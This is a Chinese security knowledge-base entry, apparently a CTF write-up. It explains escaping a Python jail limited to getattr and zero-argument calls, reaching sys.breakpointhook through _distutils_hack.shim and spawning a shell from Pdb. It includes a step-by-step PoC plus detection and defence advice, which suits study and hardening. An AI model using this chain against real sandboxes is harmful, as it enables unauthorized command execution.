---
id: binary-pwn-sandbox-escape-getattr-call-noarg-distutils-shim-breakpointhook
title: 只暴露 getattr 与零参调用的 Python 对象 jail：取 _distutils_hack.shim 的模块 globals 调到 sys.breakpointhook 进 Pdb
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: python-getattr-call-noarg-jail-distutils-shim-breakpointhook
tags:
- python
- pyjail
- sandbox-escape
- getattr
- object-graph
- breakpoint
- pdb
- setuptools
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:15:58+08:00'
  notes: 已通读原文并逐张核对23图；getattr与零参调用两原语链、shim到breakpointhook进Pdb与图15一致；已修正PoC中popitem弹出循环需每轮从0重新导航
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-getattr-call-noarg-distutils-shim-breakpointhook/
draft: false
kb_aliases:
- get-and-call
- 无参调用 pyjail
- getattr 对象 jail
- 属性链逃逸
- breakpointhook 进 Pdb
- _distutils_hack.shim
---

## 一句话结论

当 jail 只给攻击者两个原语——“对当前对象 `getattr` 一个属性名”和“零参数调用当前对象”——时，仍可从整数 `0` 出发，经 `__class__`/`__base__`/`__subclasses__` 拿到子类列表，用 `__reversed__`+`__next__` 取到 `_distutils_hack.shim`，再用它的 `__enter__.__globals__` 拿到模块字典、以 `popitem` 逐个弹出凑到 `sys` 模块，最后零参调用 `sys.breakpointhook` 打开 Pdb 调试器获得任意命令执行。

## 原理

- 两个原语合起来等价于“对象图上任意属性读取 + 任意零参数方法调用”。虽然不能传参、不能写代码，但 CPython 的对象图全局可达：任何对象都有 `__class__`，类有 `__base__`/`__subclasses__()`，函数/方法有 `__globals__`。
- 不能下标取元素（`__getitem__` 需要参数），但 Python 容器普遍提供零参迭代原语：列表用 `__reversed__()` 得到反向迭代器，再 `__next__()` 取到元素（本例取最后一个子类）；字典用 `popitem()` 弹出键值对，用 `values()`/`keys()` 配合 `__reversed__`、`__next__` 取到目标值。
- `_distutils_hack.shim` 是 setuptools 的 `_distutils_hack` 模块中定义的类，其 `__enter__` 是 Python 函数，`__enter__.__globals__` 即 `_distutils_hack` 模块的全局字典，其中包含该模块 `import` 的 `sys`。安装 setuptools 的 CPython 环境里该子类通常已加载，出现在 `object.__subclasses__()` 列表尾部。
- `sys.breakpointhook` 默认是 `pdb.set_trace` 的封装，零参调用即进入交互式调试器；Pdb 命令行不受原 jail 的“只能 getattr/零参调用”约束，可直接 `__import__("os").system(...)`，完成逃逸。
- 本质：把“能力限制”建立在“用户不能传参”上，但零参可调用对象里存在能打开新交互通道的入口（调试器、pager、help 等），一旦进入新解释环境，原有过滤全部失效。

## 触发条件

- 服务只按名字执行 `getattr(obj, user_input, obj)` 并允许把任意对象零参调用（常见于“对象探索/方法链”类交互题或演示程序）。
- 进程内已加载 setuptools 的 `_distutils_hack`（常规 `pip` 环境几乎都有），使 `_distutils_hack.shim` 出现在 `object.__subclasses__()` 中；否则需换其它带 `__globals__` 的子类（`warnings.catch_warnings`、`subprocess._wrap_close`、`codecs` 等）。
- `PYTHONBREAKPOINT` 未被设为 0，未安装禁止 `pdb`/`import`/进程创建的审计钩子，且服务提供可交互的 stdin/stdout。
- 进程对目标文件有读权限。

## 利用步骤

1. 从初始对象 `0` 取 `__class__`（int）→ `__base__`（object）→ `__subclasses__` 并调用，得到子类列表。
2. 因不能传参取下标：对列表取 `__reversed__` 并调用，再取 `__next__` 并调用，得到最后一个子类。逐一尝试确认其为 `_distutils_hack.shim`（也可用 `__subclasses__` 后反复 `__next__` 枚举）。
3. 对 `shim` 取 `__enter__`，对方法取 `__globals__`，得到 `_distutils_hack` 模块字典。
4. 对字典反复取 `popitem` 并零参调用（每轮需从 `0` 重新导航回字典，因为 `popitem` 返回的 `(key, value)` 元组会替换当前对象），弹出键值对直到剩余字典末尾值变成 `sys` 模块；再取 `values` 调用、`__reversed__` 调用、`__next__` 调用取到该 `sys`。
5. 对 `sys` 取 `breakpointhook` 并零参调用，进入 `(Pdb)`。
6. 在 Pdb 中执行 `__import__("os").system("sh")` 或 `system("cat flag")`。

## PoC

```python
# 交互序列（每步 = 一次 getattr 或一次零参调用），obj 初始为 0
ga('__class__'); ga('__base__'); ga('__subclasses__'); call()   # object.__subclasses__()
ga('__reversed__'); call(); ga('__next__'); call()              # 取列表最后一个子类
# 确认是 _distutils_hack.shim 后：
ga('__enter__'); ga('__globals__')                              # _distutils_hack 模块 dict
# popitem 的返回值是弹出的 (key, value) 元组，会替换当前对象；
# 所以每轮都从 0 重新导航回该 dict 再弹一个（原文共弹 15 次，使剩余字典末尾值成为 sys）
for _ in range(15):
    ga('__class__'); ga('__base__'); ga('__subclasses__'); call()
    ga('__reversed__'); call(); ga('__next__'); call()          # 回到 _distutils_hack.shim
    ga('__enter__'); ga('__globals__')                          # 回到模块 dict
    ga('popitem'); call()
ga('values'); call(); ga('__reversed__'); call(); ga('__next__'); call()
ga('breakpointhook'); call()                                    # 进入 Pdb
# (Pdb) __import__("os").system("sh")
```

```text
# 关键依赖说明：不带 __globals__ 的类无法直达模块字典；
# 若 shim 不在子类列表，换 warnings.catch_warnings 等含 Python 级 __init__/方法的类，
# 或继续 popitem/__next__ 遍历其它子类寻找同构入口。
```

## 变体与关联

- 其它“零参可调用且打开新通道”的入口：`code.InteractiveConsole.interact`、`pydoc` pager 调起分页器执行命令、`help`/`license` 类交互、`os.system` 之外需要参数的方法可用默认参数或绑定部分参数的对象替代。
- 子类遍历的入口类很多：`warnings.catch_warnings`、`subprocess._wrap_close`、`importlib` 引导类、`_distutils_hack.shim`；按运行时是否存在选择，而不是硬编码下标。
- 关联：[[binary-pwn-sandbox-escape-python-jail-subclass-traversal]]（一般式子类遍历到 os/subprocess）、[[binary-pwn-sandbox-escape-python-jail-breakpoint-pdb]]（可直接输入 `breakpoint()` 的简化场景）；本条强调“不能传参、不能写代码”的受限原语下如何仍凑出该链。
- 边界：若 getattr 有属性名白名单、禁止下划线属性，或零参调用只允许特定方法，本条链失效；若 `_distutils_hack` 未加载且无其它可达模块字典类，也需另寻入口。

## 检测与防御

- 检测：监控交互流中出现 `__class__`、`__base__`、`__subclasses__`、`__globals__`、`popitem`、`breakpointhook` 等属性名序列；进程意外进入 `(Pdb)` 或派生 shell；审计日志中的 import/进程创建事件。
- 防御：不要把通用 getattr/零参调用暴露给不可信输入，改为固定动作白名单（运算是预先定义的函数表，而不是任意方法名）；禁止下划线属性与危险模块进入对象图；设置 `PYTHONBREAKPOINT=0`，用 `sys.addaudithook` 拦截 `pdb`/`import`/`os.system`/子进程；以最小权限、无 tty、seccomp 隔离运行，flag 不可读。
